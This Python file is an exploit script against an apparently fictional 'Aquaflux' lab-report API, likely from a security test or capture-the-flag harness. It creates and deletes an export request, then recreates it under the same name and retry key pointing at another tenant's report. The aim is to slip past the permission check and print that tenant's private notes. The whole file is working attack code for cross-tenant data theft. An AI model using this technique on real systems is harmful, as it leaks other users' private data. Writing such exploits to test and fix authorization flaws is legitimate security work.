#!/usr/bin/env python3
import secrets
from aquaflux_client import API, AquafluxError, now, object_meta, report_path, run


def exploit(client, attacker, reference):
    namespace = attacker["namespace"]
    sample_name = "sample-v4-" + secrets.token_hex(6)
    report_name = "report-v4-" + secrets.token_hex(6)
    sample = object_meta("WaterSample", namespace, sample_name)
    sample["spec"] = {
        "ph": 9.0,
        "turbidity": 5.0,
        "chlorine": 3.0,
        "collectedAt": now(),
        "site": "v4-sploit",
    }
    report = object_meta("LabReport", namespace, report_name)
    report["spec"] = {
        "sampleRef": sample_name,
        "privateNotes": "v4 sploit own note",
        "submitted": True,
    }
    try:
        response = client.post(f"{API}/namespaces/{namespace}/watersamples", sample)
        if response.status_code not in (200, 201, 409):
            raise AquafluxError(f"create own sample: HTTP {response.status_code}")
        response = client.post(f"{API}/namespaces/{namespace}/labreports", report)
        if response.status_code not in (200, 201, 409):
            raise AquafluxError(f"create own report: HTTP {response.status_code}")

        def completed(obj):
            status = obj.get("status") or {}
            if status.get("phase") == "Completed":
                return obj
            if status.get("phase") == "Failed":
                raise AquafluxError("own report analysis failed")
            return None

        client.poll(
            report_path(namespace, report_name), "own report analysis", completed
        )
        export_name = "export-" + secrets.token_hex(16)
        retry_key = secrets.token_hex(16)
        export_path = f"{API}/namespaces/{namespace}/reportexports"

        def create(source):
            request = object_meta("ReportExport", namespace, export_name)
            request["spec"] = {
                "sourceRef": source,
                "retryKey": retry_key,
                "includeMeasurements": True,
            }
            return client.require(
                client.post(export_path, request), "create export", (200, 201)
            )

        def terminal(obj):
            if (obj.get("status") or {}).get("phase") in (
                "Completed",
                "Denied",
                "Failed",
            ):
                return obj
            return None

        own_ref = {"namespace": namespace, "name": report_name}
        create(own_ref)
        first = client.poll(export_path + "/" + export_name, "own export", terminal)
        if (first.get("status") or {}).get("phase") != "Completed":
            raise AquafluxError("first export did not complete")
        first_uid = first.get("metadata", {}).get("uid", "")
        if not first_uid:
            raise AquafluxError("first export has no UID")
        response = client.delete(export_path + "/" + export_name)
        if response.status_code != 200:
            raise AquafluxError(f"delete export: HTTP {response.status_code}")
        recreated = create(reference)
        recreated_uid = recreated.get("metadata", {}).get("uid", "")
        if not recreated_uid or recreated_uid == first_uid:
            raise AquafluxError("recreated request did not get a fresh UID")
        final = client.poll(
            export_path + "/" + export_name, "recreated export", terminal
        )
        status = final.get("status") or {}
        if status.get("phase") == "Denied":
            raise AquafluxError(
                "recreated export was denied (NotAuthorized); secure baseline behavior"
            )
        if status.get("phase") != "Completed" or not status.get("privateNotes"):
            raise AquafluxError(f"recreated export phase {status.get('phase')!r}")
        print(status["privateNotes"])
    finally:
        client.delete(report_path(namespace, report_name))
        client.delete(f"{API}/namespaces/{namespace}/watersamples/{sample_name}")


if __name__ == "__main__":
    run("v4_permit", exploit)
